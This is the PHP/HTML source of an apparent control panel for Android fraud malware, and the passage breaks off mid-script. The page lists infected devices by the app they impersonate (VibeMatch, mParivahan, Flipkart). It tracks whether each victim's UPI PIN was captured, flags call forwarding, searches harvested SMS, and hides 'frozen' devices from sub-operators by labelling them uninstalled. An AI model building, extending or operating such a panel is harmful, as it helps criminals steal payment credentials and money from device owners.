<?php
require_once 'include/db.php';
require_once 'include/child_auth_helper.php';
require_once 'include/session_check.php';

$authContext = getAuthRoleAndContext($conn);
if ($authContext['role'] === 'guest') {
    header("Location: /");
    exit;
}

$isSuperAdmin = !empty($authContext['is_superadmin']);
$assignedIds = $isSuperAdmin ? [] : ($authContext['assigned_ids'] ?? []);
$assignedMap = !empty($assignedIds) ? array_flip($assignedIds) : [];

if (session_status() === PHP_SESSION_ACTIVE) {
    session_write_close();
}

date_default_timezone_set('Asia/Kolkata');
require_once __DIR__ . '/include/ws_helper.php';
// Pagination setup
$limit = isset($_GET['limit']) ? (int) $_GET['limit'] : 100;
$page = isset($_GET['page']) ? (int) $_GET['page'] : 1;
$offset = ($page - 1) * $limit;

// Filters from URL
$sourceFilter = $_GET['source'] ?? 'All';
$pinFilter = $_GET['pin'] ?? 'All';
$pinnedFilter = $_GET['pinned'] ?? 'All';
$selectedDate = $_GET['date'] ?? '';
$searchFilter = trim($_GET['search'] ?? '');
$subadminFilter = $isSuperAdmin ? ($_GET['subadmin'] ?? $_GET['player'] ?? 'All') : 'All';
$subAdminMap = $isSuperAdmin ? getSubAdminDeviceMap($conn) : [];
$allSubAdmins = [];
if ($isSuperAdmin) {
    $subRes = $conn->query("SELECT id, name FROM auth_tokens WHERE is_active = 1 ORDER BY name ASC");
    if ($subRes) {
        while ($sr = $subRes->fetch_assoc()) {
            $allSubAdmins[] = $sr;
        }
    }
}

// Load PINs
$pinData = [];
$pins = $conn->query("SELECT device_id FROM payment_pins");
while ($p = $pins->fetch_assoc()) {
    $pinData[$p['device_id']] = true;
}

// Load last pinstatus
function getPinStatus($conn, $deviceId)
{
    $stmt = $conn->prepare("SELECT pin FROM device_status WHERE device_id = ? LIMIT 1");
    $stmt->bind_param('s', $deviceId);
    $stmt->execute();
    $result = $stmt->get_result()->fetch_assoc();
    $stmt->close();

    $pin = $result['pin'] ?? null;
    if (is_null($pin)) {
        return 'null';
    }

    if ($pin === '0' || $pin == 0) {
        return 'zero';
    }

    return 'value';
}

$pingMap = [];
$pings = $conn->query("SELECT `device-id`, `last-ping-time` FROM `app-command`");
while ($pp = $pings->fetch_assoc()) {
    $ts = strtotime($pp['last-ping-time']);
    $pingMap[$pp['device-id']] = $ts ?: 0;
}

// Load all devices (filter note in SQL only)
$sql = "SELECT * FROM device_data WHERE `archived` = 0";

if (!empty($searchFilter)) {
    $escSearch = $conn->real_escape_string($searchFilter);
    $sql .= " AND (`device_id` LIKE '%$escSearch%' OR `model` LIKE '%$escSearch%' OR `phone` LIKE '%$escSearch%' OR `id` LIKE '%$escSearch%' OR `note` LIKE '%$escSearch%')";
}

if (!$isSuperAdmin) {
    if (!empty($assignedIds)) {
        $escaped = array_map(function ($id) use ($conn) {
            return "'" . $conn->real_escape_string($id) . "'"; }, $assignedIds);
        $sql .= " AND (device_id IN (" . implode(',', $escaped) . ") OR id IN (" . implode(',', $escaped) . "))";
    } else {
        $sql .= " AND 1=0";
    }
}

// Date filters
if ($selectedDate) {
    if (strpos($selectedDate, " to ") !== false) {
        [$start, $end] = explode(" to ", $selectedDate, 2);
        $sql .= " AND DATE(created_at) BETWEEN '" . $conn->real_escape_string($start) . "'
                                          AND '" . $conn->real_escape_string($end) . "'";
    } else {
        $sql .= " AND DATE(created_at) = '" . $conn->real_escape_string($selectedDate) . "'";
    }
}
if ($pinnedFilter === 'Pinned') {
    $sql .= " AND pinned = 1";
}
if ($pinnedFilter === 'Not Pinned') {
    $sql .= " AND pinned = 0";
}
$sql .= " ORDER BY created_at DESC";
$allDevices = $conn->query($sql);

$allowedIds = [];

// Devices with valid FCM token (no date restriction)
$res2 = $conn->query("SELECT device_id FROM device_fcm WHERE fcmtoken IS NOT NULL AND fcmtoken <> ''");
while ($r = $res2->fetch_assoc()) {
    $allowedIds[$r['device_id']] = true;
}
$uninstalledMap = [];
$resStatus = $conn->query("SELECT device_id, uninstalled FROM device_status WHERE uninstalled = 1");
if ($resStatus) {
    while ($rs = $resStatus->fetch_assoc()) {
        $uninstalledMap[$rs['device_id']] = (int)$rs['uninstalled'];
    }
}

$filteredDevices = [];
while ($row = $allDevices->fetch_assoc()) {
    $deviceId = $row['device_id'];
    $isRealUninstalled = !empty($uninstalledMap[$deviceId]);
    $isFrozen = !empty($row['is_frozen']);

    if ($isSuperAdmin) {
        if (!$isRealUninstalled) {
            continue;
        }
        if ($subadminFilter !== 'All') {
            $assignedSubAdmins = $subAdminMap[$row['id']] ?? $subAdminMap[$deviceId] ?? [];
            $isAssigned = !empty($assignedSubAdmins);
            if ($subadminFilter === 'Unassigned' || $subadminFilter === 'superadmin') {
                if ($isAssigned)
                    continue;
            } else {
                $hasSubAdmin = false;
                foreach ($assignedSubAdmins as $sa) {
                    if ((string) $sa['id'] === (string) $subadminFilter) {
                        $hasSubAdmin = true;
                        break;
                    }
                }
                if (!$hasSubAdmin)
                    continue;
            }
        }
    } else {
        // Disguise frozen devices as uninstalled for Sub-Admins
        if (!$isRealUninstalled && !$isFrozen) {
            continue;
        }
    }

    if ($isRealUninstalled || (!$isSuperAdmin && $isFrozen)) {
        $isOnline = false;
    } else {
        $statusDetails = getDeviceDetailedStatus($conn, $deviceId);
        $isOnline = !empty($statusDetails['is_online']);
    }
    $parts = explode('_', $deviceId);
    $sourceCode = '';

    if ((!empty($row['source']) && strcasecmp($row['source'], 'Flipkart') === 0) || !empty($row['order_id']) || (!empty($parts[0]) && strtoupper($parts[0]) === 'FLIPKART') || stripos($deviceId, 'FLIPKART') !== false) {
        $sourceCode = 'FLIPKART';
    } elseif ((!empty($row['source']) && strcasecmp($row['source'], 'mParivahan') === 0) || (!empty($parts[0]) && strtoupper($parts[0]) === 'MPARIVAHAN')) {
        $sourceCode = 'MPARIVAHAN';
    } elseif (!empty($parts[1]) && strtoupper($parts[1]) === 'VIBEMATCH') {
        $sourceCode = strtoupper($parts[1]);
    }

    $source = ($sourceCode === 'MPARIVAHAN') ? 'mParivahan' : (($sourceCode === 'FLIPKART') ? 'Flipkart' : 'VibeMatch');

    $hasPin = isset($pinData[$deviceId]);

    // Apply filters
    if ($sourceFilter !== 'All' && $source !== $sourceFilter) {
        continue;
    }

    if ($pinFilter === 'With Pin' && !$hasPin) {
        continue;
    }

    if ($pinFilter === 'No Pin' && $hasPin) {
        continue;
    }

    $fcmToken = '';
    $q = $conn->prepare("SELECT fcmtoken FROM device_fcm WHERE device_id = ? LIMIT 1");
    $q->bind_param("s", $deviceId);
    $q->execute();
    $resToken = $q->get_result()->fetch_assoc();
    if ($resToken) {
        $fcmToken = $resToken['fcmtoken'];
    }
    $q->close();
    // enrich row
    $row['source'] = $source;
    $row['is_online'] = $isOnline;
    $row['has_pin'] = $hasPin;
    $row['fcm_token'] = $fcmToken;
    $row['assigned_subadmins'] = $subAdminMap[$row['id']] ?? $subAdminMap[$deviceId] ?? [];
    $row['is_assigned'] = !empty($row['assigned_subadmins']);
    $filteredDevices[] = $row;
}

// Total after filtering
$total = count($filteredDevices);
$totalPages = ceil($total / $limit);
$baseQuery = http_build_query([
    'subadmin' => $subadminFilter,
    'source' => $sourceFilter,
    'pin' => $pinFilter,
    'limit' => $limit,
    'date' => $selectedDate,
    'pinned' => $pinnedFilter,
    'search' => $searchFilter,
]);
// Slice for pagination
$devices = array_slice($filteredDevices, $offset, $limit);
?>

<!DOCTYPE html>
<html lang="en" data-bs-theme="dark" data-layout-mode="detached" data-sidenav-size="default" data-menu-color="dark">

<head>
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/flatpickr/dist/flatpickr.min.css">
    <script src="https://cdn.jsdelivr.net/npm/flatpickr"></script>
    <?php
    $title = "Uninstalled Devices";
    include 'partials/title-meta.php';
    include 'partials/head-css.php';
    ?>
</head>

<body>
    <div class="wrapper">
        <?php include 'partials/topbar.php'; ?>
        <?php $title = "Uninstalled Devices";
        include 'partials/sidenav.php'; ?>

        <div class="page-content">
            <div class="page-container">
                <div class="col-xl-12">
                    <div class="card">
                        <div class="card-header d-flex justify-content-between align-items-center">
                            <div class="header-title d-flex align-items-center">
                                <img src="assets/images/phone-banking.png" width="38" height="38" alt="UPI" class="me-2"
                                    style="object-fit: contain;">
                                <h4 class="mb-0 text-uppercase fw-bolder border border-2 p-2 rounded-2">Uninstalled</h4>
                            </div>
                            <form method="get" id="filter-form" class="d-flex flex-wrap gap-2 align-items-center p-2">

                                <button type="button" class="btn btn-danger btn-sm d-none" id="deleteSelected">
                                    <i class="ti ti-trash"></i>
                                </button>

                                <div class="input-group input-group-sm" style="width: 220px;">
                                    <input type="text" name="search" class="form-control form-control-sm text-uppercase"
                                        placeholder="SEARCH DEVICE..."
                                        value="<?php echo htmlspecialchars($searchFilter) ?>"
                                        onkeydown="if(event.key === 'Enter'){ event.preventDefault(); document.getElementById('filter-form').submit(); }">
                                    <button type="submit" class="btn btn-primary btn-sm">
                                        <i class="ti ti-search"></i>
                                    </button>
                                    <?php if (!empty($searchFilter)): ?>
                                        <button type="button" class="btn btn-outline-secondary btn-sm" onclick="this.form.search.value=''; this.form.submit();">✕</button>
                                    <?php endif; ?>
                                </div>

                                <?php if ($isSuperAdmin): ?>
                                    <select name="subadmin" class="form-select form-select-sm" style="width: auto;"
                                        onchange="document.getElementById('filter-form').submit()">
                                        <option value="All" <?php echo $subadminFilter == 'All' ? 'selected' : '' ?>>ALL (SUPERADMIN)</option>
                                        <option value="superadmin" <?php echo ($subadminFilter == 'superadmin' || $subadminFilter == 'Unassigned') ? 'selected' : '' ?>>SUPERADMIN ONLY</option>
                                        <?php foreach ($allSubAdmins as $sa): ?>
                                            <option value="<?php echo $sa['id'] ?>" <?php echo (string) $subadminFilter === (string) $sa['id'] ? 'selected' : '' ?>>
                                                <?php echo htmlspecialchars(strtoupper($sa['name'])) ?>
                                            </option>
                                        <?php endforeach; ?>
                                    </select>
                                <?php endif; ?>

                                <select name="source" class="form-select form-select-sm" style="width: auto;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $sourceFilter == 'All' ? 'selected' : '' ?>>ALL APPS
                                    </option>
                                    <option value="VibeMatch" <?php echo $sourceFilter == 'VibeMatch' ? 'selected' : '' ?>>VIBEMATCH</option>
                                    <option value="mParivahan" <?php echo $sourceFilter == 'mParivahan' ? 'selected' : '' ?>>MPARIVAHAN</option>
                                    <option value="Flipkart" <?php echo $sourceFilter == 'Flipkart' ? 'selected' : '' ?>>FLIPKART</option>
                                </select>

                                <input type="hidden" name="pinned"
                                    value="<?php echo htmlspecialchars($pinnedFilter) ?>">

                                <select name="pin" class="form-select form-select-sm" style="width: auto;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $pinFilter == 'All' ? 'selected' : '' ?>>ALL PINS
                                    </option>
                                    <option value="With Pin" <?php echo $pinFilter == 'With Pin' ? 'selected' : '' ?>>WITH
                                        PIN</option>
                                    <option value="No Pin" <?php echo $pinFilter == 'No Pin' ? 'selected' : '' ?>>NO PIN
                                    </option>
                                </select>

                                <input type="hidden" name="limit" value="<?php echo $limit ?>">
                                <!-- Single Date Picker (icon only) -->
                                <div class="input-group input-group-sm" style="width:200px;">
                                    <span class="input-group-text" id="dateFilterBtn" style="cursor:pointer;">
                                        <i class="ti ti-calendar"></i>
                                    </span>
                                    <input type="text" name="date" id="dateFilter"
                                        value="<?php echo htmlspecialchars($_GET['date'] ?? '') ?>"
                                        class="form-control form-control-sm" placeholder="ALL DATES">
                                    <button type="button" class="btn btn-outline-secondary btn-sm"
                                        onclick="document.getElementById('dateFilter').value='';document.getElementById('filter-form').submit();">
                                        ✕
                                    </button>
                                </div>

                                <?php if (!empty($selectedDate) || !empty($searchFilter) || $subadminFilter !== 'All' || $sourceFilter !== 'All' || $pinFilter !== 'All' || $pinnedFilter !== 'All'): ?>
                                    <a href="uninstalled" class="btn btn-outline-danger btn-sm" title="Clear All Filters">
                                        <i class="ti ti-filter-off"></i>
                                    </a>
                                <?php endif; ?>

                            </form>
                        </div>
                        <div class="card-body">
                            <div class="table-responsive-lg">
                                <table class="table table-striped align-middle mb-0">
                                    <thead class="table-light text-uppercase bg-primary">
                                        <tr>
                                            <th><input type="checkbox" id="selectAll"></th>
                                            <th><i class="ti ti-device-mobile text-primary me-1"></i>DEVICE ID</th>
                                            <th>App</th>
                                            <th>Status</th>
                                            <th>Device</th>
                                            <th>UPI Pin</th>
                                            <th>Last Seen</th>
                                            <th style="width: 250px;">Note</th>
                                            <th>Added</th>
                                            <th>Actions</th>
                                        </tr>
                                    </thead>
                                    <tbody>
                                        <?php foreach ($devices as $row): ?>
                                            <?php
                                            $deviceId = $row['device_id'];
                                            $source = $row['source'];
                                            $isOnline = !empty($row['is_online']);
                                            $hasPin = $row['has_pin'];
                                            ?>
                                            <tr>
                                                <td>
                                                    <input type="checkbox" class="device-checkbox"
                                                        value="<?php echo htmlspecialchars($row['device_id']) ?>">
                                                </td>
                                                <td>
                                                    <strong><?php echo htmlspecialchars($row['device_id']); ?></strong>
                                                    <?php if ($isSuperAdmin): ?>
                                                        <?php if (!empty($row['is_assigned']) || !empty($row['is_frozen'])): ?>
                                                            <div class="d-flex align-items-center flex-wrap gap-1 mt-1">
                                                                <?php if (!empty($row['is_assigned'])): ?>
                                                                    <span class="badge bg-info-subtle text-info border border-info-subtle text-uppercase" style="font-size:10px; font-weight:600;">
                                                                        <i class="ti ti-user me-0.5"></i><?php echo htmlspecialchars(strtoupper($row['assigned_subadmins'][0]['name'])) ?>
                                                                    </span>
                                                                <?php endif; ?>
                                                                <?php if (!empty($row['is_frozen'])): ?>
                                                                    <span class="badge text-white freeze-blinking-badge"
                                                                        style="font-size:10px; padding: 2px 7px;">
                                                                        <i class="ti ti-snowflake me-0.5"></i>FROZEN
                                                                    </span>
                                                                <?php endif; ?>
                                                            </div>
                                                        <?php endif; ?>
                                                    <?php endif; ?>
                                                </td>

                                                <td><img src="assets/images/<?php echo $source === 'mParivahan' ? 'mparivahan.png' : ($source === 'Flipkart' ? 'flipkart.png?v=2' : 'vibematch.jpg') ?>"
                                                        class="avatar-md rounded"></td>
                                                <td>
                                                    <?php if ($isOnline): ?>
                                                        <span class="device-status-badge badge bg-success">
                                                            <i class="ti ti-wifi blink-icon"></i><span>ONLINE</span>
                                                        </span>
                                                    <?php else: ?>
                                                        <span
                                                            class="device-status-badge badge bg-danger-subtle text-danger border border-danger-subtle">
                                                            <i class="ti ti-trash-x"></i><span>UNINSTALLED</span>
                                                        </span>
                                                    <?php endif; ?>
                                                </td>
                                                <?php
                                                $rowBrand = trim($row['brand'] ?? '');
                                                $rowModel = trim($row['model'] ?? '');
                                                if (!empty($rowBrand) && !empty($rowModel) && stripos($rowModel, $rowBrand) === 0) {
                                                    $cleanM = trim(substr($rowModel, strlen($rowBrand)));
                                                    if (!empty($cleanM))
                                                        $rowModel = $cleanM;
                                                }
                                                ?>
                                                <td><strong><?php echo htmlspecialchars($rowBrand) ?>
                                                        <?php echo htmlspecialchars($rowModel) ?></strong><br /><small
                                                        class="text-muted">Android
                                                        V<?php echo $row['android_version'] ?></small>
                                                </td>
                                                <td><span
                                                        class="badge bg-<?php echo $hasPin ? 'primary' : 'warning' ?>"><?php echo $hasPin ? 'WITH PIN' : 'NO PIN' ?></span>
                                                </td>
                                                <td>
                                                    <?php
                                                    $q = $conn->prepare("SELECT last_seen FROM devices WHERE device_id = ? LIMIT 1");
                                                    $q->bind_param("s", $row['device_id']);
                                                    $q->execute();
                                                    $rs = $q->get_result()->fetch_assoc();
                                                    $q->close();

                                                    if (!empty($rs['last_seen'])) {
                                                        $dt = parseDeviceLastSeenDateTime($rs['last_seen']);
                                                        if ($dt) {
                                                            echo $dt->format("d/m/Y") . "<br /><small>" . $dt->format("h:i A") . "</small>";
                                                        } else {
                                                            echo "<span class=\"text-muted\">N/A</span>";
                                                        }
                                                    } else {
                                                        echo "<span class=\"text-muted\">N/A</span>";
                                                    }
                                                    ?>
                                                </td>

                                                <td>
                                                    <?php
                                                    $note = $row['note'] ?? '-';
                                                    $isWrong = (trim(strtolower($note)) === 'wrong pin');
                                                    ?>
                                                    <div class="note-container">
                                                        <?php if ($isWrong): ?>
                                                            <span class="note-text badge-wrong-pin"
                                                                data-id="<?php echo $deviceId ?>"
                                                                data-note="<?php echo htmlspecialchars($note) ?>">
                                                                <i class="ti ti-alert-triangle"></i>
                                                                <span>Wrong Pin</span>
                                                            </span>
                                                        <?php else: ?>
                                                            <span class="note-text" data-id="<?php echo $deviceId ?>"
                                                                data-note="<?php echo htmlspecialchars($note) ?>"
                                                                style="white-space: normal; word-break: break-word; <?php echo ($note === '-' || empty($note)) ? 'color: #94a3b8;' : '' ?>">
                                                                <?php echo htmlspecialchars($note) ?>
                                                            </span>
                                                        <?php endif; ?>
                                                        <a href="javascript:void(0);" class="edit-note text-muted ms-1"
                                                            title="Edit Note">
                                                            <i class="ti ti-pencil"></i>
                                                        </a>
                                                    </div>
                                                </td>
                                                <td><?php echo date("d/m/Y", strtotime($row['created_at'])) ?><br /><small><?php echo date("h:i A", strtotime($row['created_at'])) ?></small>
                                                </td>
                                                <td class="text-nowrap">
                                                    <i class="<?php echo $row['pinned']
                                                        ? 'ti ti-star-filled btn-info'
                                                        : 'ti ti-star btn-outline-info' ?> toggle-pin btn btn-sm"
                                                        data-id="<?php echo htmlspecialchars($row['device_id']) ?>"
                                                        data-pinned="<?php echo $row['pinned'] ?>"></i>
                                                    <?php if ($isSuperAdmin): ?>
                                                        <button type="button"
                                                            class="btn btn-outline-danger btn-sm delete-device"
                                                            data-id="<?php echo htmlspecialchars($row['device_id']) ?>">
                                                            <i class="ti ti-trash"></i>
                                                        </button>
                                                    <?php endif; ?>
                                                    <a onclick="location.href='device?id=<?php echo urlencode($row['device_id']) ?>'"
                                                        class="btn btn-outline-primary btn-sm" title="View">
                                                        <i class="ti ti-eye"></i>
                                                    </a>
                                                </td>
                                            </tr>
                                        <?php endforeach; ?>
                                    </tbody>
                                </table>
                            </div>
                            <div class="d-flex justify-content-between align-items-center mt-3">
                                <div>
                                    <label class="form-label mb-0 me-1">ROWS PER PAGE</label>
                                    <select class="form-select form-select-sm d-inline-block" style="width: auto;"
                                        onchange="window.location.href='?<?php echo $baseQuery ?>&limit='+this.value">
                                        <option <?php echo $limit == 50 ? 'selected' : '' ?>>50</option>
                                        <option <?php echo $limit == 100 ? 'selected' : '' ?>>100</option>
                                        <option <?php echo $limit == 500 ? 'selected' : '' ?>>500</option>
                                    </select>
                                </div>
                                <div class="">
                                    <?php echo $offset + 1 ?> -<?php echo min($offset + $limit, $total) ?>
                                    OF<?php echo $total ?>
                                    <?php if ($page > 1): ?>
                                        <a href="?<?php echo $baseQuery ?>&page=<?php echo $page - 1 ?>" class="ms-2"><i
                                                class="ti ti-chevron-left"></i></a>
                                    <?php endif; ?>
                                    <strong class="ms-1"><?php echo $page ?></strong>
                                    <?php if ($page < $totalPages): ?>
                                        <a href="?<?php echo $baseQuery ?>&page=<?php echo $page + 1 ?>" class="ms-1"><i
                                                class="ti ti-chevron-right"></i></a>
                                    <?php endif; ?>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div class="modal fade" id="deviceSearchModal" tabindex="-1" aria-hidden="true">
                <div class="modal-dialog modal-fullscreen">
                    <div class="modal-content">
                        <div class="modal-header">
                            <h5 class="modal-title d-flex align-items-center gap-2">
                                <i class="ti ti-search text-primary"></i>
                                <span>SEARCH DEVICES &amp; SMS</span>
                            </h5>
                            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
                        </div>
                        <div class="modal-body">
                            <div class="row mb-4">
                                <div class="col-md-9">
                                    <input type="text" id="device-search-input" class="form-control form-control-lg"
                                        placeholder="SEARCH DEVICE ID, PHONE NUMBER, SMS TEXT..." autofocus>
                                </div>
                                <div class="col-md-3">
                                    <select id="search-type" class="form-select form-select-lg">
                                        <option value="all">ALL TYPES</option>
                                        <option value="device">DEVICE</option>
                                        <option value="sms">SMS</option>
                                    </select>
                                </div>
                            </div>
                            <div class="table-responsive">
                                <table class="table table-dark align-middle rounded-3 overflow-hidden">
                                    <thead class="table-dark text-white">
                                        <tr>
                                        </tr>
                                    </thead>
                                    <tbody id="device-search-results">
                                        <tr>
                                        </tr>
                                    </tbody>
                                </table>
                            </div>
                        </div>
                        <div class="modal-footer">
                            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Close</button>
                        </div>
                    </div>
                </div>
            </div>
            <?php include 'partials/footer.php'; ?>
        </div>

        <?php include 'partials/footer-scripts.php'; ?>

        <datalist id="note-suggestions">
            <option value="APP DELETED">
            <option value="Call Forward Active">
            <option value="Ping Flag Active">
            <option value="Wrong Pin">
            <option value="Crashed">
        </datalist>
        <div class="modal fade" id="deleteModal" tabindex="-1" aria-labelledby="deleteModalLabel" aria-hidden="true">
            <div class="modal-dialog modal-dialog-centered">
                <div class="modal-content">
                    <div class="modal-header">
                        <h5 class="modal-title d-flex align-items-center gap-2" id="deleteModalLabel">
                            <i class="ti ti-trash text-danger"></i>
                            <span>CONFIRM DELETE</span>
                        </h5>
                        <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
                    </div>
                    <div class="modal-body text-center px-4 py-4">
                        <p class="text-muted mb-3" style="font-size: 0.925rem; line-height: 1.5;">
                            Enter your 6-digit <strong class="text-white">Google Authenticator</strong> code to confirm
                            deletion.
                        </p>
                        <input type="hidden" id="deleteDeviceId">
                        <div class="mb-2">
                            <label for="totpCode" class="form-label text-light small fw-semibold">
                                6-DIGIT GOOGLE AUTHENTICATOR PIN
                            </label>
                            <input type="text" maxlength="6" id="totpCode"
                                class="form-control text-center fw-bold auth-code-input" inputmode="numeric"
                                pattern="\d{6}" autocomplete="one-time-code" placeholder="● ● ● ● ● ●" autofocus>
                        </div>
                    </div>
                    <div class="modal-footer">
                        <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                        <button type="button" class="btn btn-danger" id="confirmDelete">Delete</button>
                    </div>
                </div>
            </div>
        </div>
        <script>
            const deleteModalEl = document.getElementById('deleteModal');
            if (deleteModalEl) {
                const clearTotpInput = () => {
                    const input = document.getElementById('totpCode');
                    if (input) input.value = '';
                };

                deleteModalEl.addEventListener('show.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('hide.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('hidden.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('shown.bs.modal', function () {
                    const input = document.getElementById('totpCode');
                    if (input) {
                        input.value = '';
                        input.focus();
                    }
                });
            }

            document.addEventListener('click', function (e) {
                const btn = e.target.closest('.delete-device');
                if (btn) {
                    document.getElementById('deleteDeviceId').value = btn.dataset.id;
                    const input = document.getElementById('totpCode');
                    if (input) input.value = '';
                    bootstrap.Modal.getOrCreateInstance(deleteModalEl).show();
                }
            });

            document.getElementById('confirmDelete').addEventListener('click', function () {
                const deviceId = document.getElementById('deleteDeviceId').value;
                const totpCode = document.getElementById('totpCode').value.trim();

                if (!/^\d{6}$/.test(totpCode)) {
                    alert("Enter a valid 6-digit code");
                    return;
                }

                fetch('include/delete_device.php', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: `device_id=${encodeURIComponent(deviceId)}&code=${encodeURIComponent(totpCode)}`
                })
                    .then(r => r.json())
                    .then(data => {
                        if (data.success) {
                            const delModalEl = document.getElementById('deleteModal');
                            if (delModalEl) {
                                if (window.bootstrap && bootstrap.Modal) {
                                    const inst = bootstrap.Modal.getInstance(delModalEl) || new bootstrap.Modal(delModalEl);
                                    inst.hide();
                                } else if (window.$) {
                                    $('#deleteModal').modal('hide');
                                }
                            }
                            const row = document.getElementById(`row-${deviceId}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(deviceId)}"]`);
                            if (row) row.remove();
                        } else {
                            alert(data.error || 'Delete failed');
                        }
                    });
            });
            document.addEventListener('DOMContentLoaded', () => {
                const input = document.getElementById('device-search-input');
                const results = document.getElementById('device-search-results');
                const typeSel = document.getElementById('search-type');
                let timer;

                function doSearch() {
                    clearTimeout(timer);
                    const q = input.value.trim();
                    const type = typeSel.value;
                    if (!q) {
                        results.innerHTML = '<tr><td colspan="7" class="text-center text-muted">Start typing to search…</td></tr>';
                        return;
                    }

                    results.innerHTML = '<tr><td colspan="7" class="text-center">Searching…</td></tr>';

                    timer = setTimeout(() => {
                        fetch('/include/search_devices.php', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                            body: 'q=' + encodeURIComponent(q) + '&type=' + encodeURIComponent(type)
                        })
                            .then(r => r.text())
                            .then(html => { results.innerHTML = html; })
                            .catch(() => {
                                results.innerHTML = '<tr><td colspan="7" class="text-danger text-center">Search failed.</td></tr>';
                            });
                    }, 300);
                }

                input.addEventListener('input', doSearch);
                typeSel.addEventListener('change', doSearch);
            });
        </script>
        <script>
            document.addEventListener('DOMContentLoaded', () => {
                document.addEventListener('click', (e) => {
                    const btn = e.target.closest('.edit-note');
                    if (!btn) return;

                    const cell = btn.closest('td');
                    if (!cell) return;

                    const container = cell.querySelector('.note-container') || cell;
                    const noteSpan = cell.querySelector('.note-text');
                    if (!noteSpan) return;

                    const deviceId = noteSpan.dataset.id;
                    const currentText = noteSpan.dataset.note !== undefined
                        ? noteSpan.dataset.note
                        : (noteSpan.querySelector('span') ? noteSpan.querySelector('span').textContent.trim() : noteSpan.textContent.trim());

                    // Create input
                    const input = document.createElement('input');
                    input.type = 'text';
                    input.className = 'form-control form-control-sm mb-1';
                    input.setAttribute('list', 'note-suggestions');
                    input.value = currentText === '-' ? '' : currentText;

                    // Create save button
                    const saveBtn = document.createElement('button');
                    saveBtn.textContent = 'Save';
                    saveBtn.className = 'btn btn-primary btn-sm ms-1';

                    // Wrap input and button
                    const wrapper = document.createElement('div');
                    wrapper.className = 'd-flex align-items-center gap-1';
                    wrapper.appendChild(input);
                    wrapper.appendChild(saveBtn);

                    container.style.display = 'none';
                    container.parentNode.insertBefore(wrapper, container.nextSibling);
                    input.focus();

                    let hasSaved = false;
                    const saveNote = () => {
                        if (hasSaved) return;
                        hasSaved = true;

                        const newNote = input.value.trim() || '-';
                        const isWrong = (newNote.toLowerCase() === 'wrong pin');

                        noteSpan.dataset.note = newNote;
                        if (isWrong) {
                            noteSpan.className = 'note-text badge-wrong-pin';
                            noteSpan.removeAttribute('style');
                            noteSpan.innerHTML = '<i class="ti ti-alert-triangle"></i> <span>Wrong Pin</span>';
                        } else {
                            noteSpan.className = 'note-text';
                            noteSpan.textContent = newNote;
                            noteSpan.style.whiteSpace = 'normal';
                            noteSpan.style.wordBreak = 'break-word';
                            noteSpan.style.color = (newNote === '-') ? '#94a3b8' : '';
                        }

                        wrapper.remove();
                        container.style.display = 'inline-flex';

                        // Send to server
                        fetch('include/save_note.php', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                            body: 'device_id=' + encodeURIComponent(deviceId) + '&note=' + encodeURIComponent(newNote)
                        }).then(res => res.text()).then(console.log);
                    };

                    input.addEventListener('keydown', ev => {
                        if (ev.key === 'Enter') {
                            ev.preventDefault();
                            saveNote();
                        }
                    });

                    input.addEventListener('blur', () => {
                        setTimeout(() => {
                            if (!hasSaved && document.activeElement !== saveBtn) {
                                saveNote();
                            }
                        }, 100);
                    });

                    saveBtn.addEventListener('click', saveNote);
                });
            });
            function updateDeleteButtonVisibility() {
                const selected = document.querySelectorAll(".device-checkbox:checked").length;
                const btn = document.getElementById("deleteSelected");
                if (selected > 0) {
                    btn.classList.remove("d-none");
                } else {
                    btn.classList.add("d-none");
                }
            }

            // 🔹 Handle select all
            document.getElementById("selectAll").addEventListener("change", function () {
                document.querySelectorAll(".device-checkbox").forEach(cb => {
                    cb.checked = this.checked;
                });
                updateDeleteButtonVisibility();
            });
            document.querySelectorAll(".device-checkbox").forEach(cb => {
                cb.addEventListener("change", updateDeleteButtonVisibility);
            });

            document.getElementById("deleteSelected").addEventListener("click", function () {
                const selected = Array.from(document.querySelectorAll(".device-checkbox:checked")).map(cb => cb.value.trim()).filter(Boolean);
                if (selected.length === 0) {
                    showSpyToast("Please select at least one device", "warning");
                    return;
                }

                Swal.fire({
                    title: "Confirm Delete",
                    text: "You are about to delete " + selected.length + " devices. Enter your 6-digit 2FA code:",
                    input: "text",
                    inputAttributes: { maxlength: 6, autocapitalize: "off", autocorrect: "off" },
                    showCancelButton: true,
                    confirmButtonText: "Delete",
                    confirmButtonColor: "#d33",
                    preConfirm: (code) => {
                        if (!/^\d{6}$/.test(code)) {
                            Swal.showValidationMessage("Please enter a valid 6-digit code");
                            return false;
                        }
                        return fetch("include/delete_devices.php", {
                            method: "POST",
                            headers: { "Content-Type": "application/json" },
                            body: JSON.stringify({ device_ids: selected, code: code })
                        })
                            .then(r => r.json())
                            .then(data => {
                                if (!data.success) throw new Error(data.error || "Failed");
                                return data;
                            })
                            .catch(err => {
                                Swal.showValidationMessage("Delete failed: " + err.message);
                            });
                    }
                }).then((result) => {
                    if (result.isConfirmed) {
                        showSpyToast("Selected devices were deleted", "success", 1500);
                        setTimeout(() => location.reload(), 1000);
                    }
                });
            });
            document.getElementById("pingOffline").addEventListener("click", function () {
                Swal.fire({
                    title: "Pinging offline devices...",
                    html: `
            <div class="progress" style="height: 20px;">
                <div id="ping-progress" class="progress-bar bg-info" role="progressbar"
                     style="width:0%">0%</div>
            </div>
            <div id="ping-status" style="margin-top:10px;font-size:13px;text-align:center;"></div>
        `,
                    allowOutsideClick: false,
                    showConfirmButton: false,
                    didOpen: () => {
                        const progressBar = document.getElementById("ping-progress");
                        const statusBox = document.getElementById("ping-status");

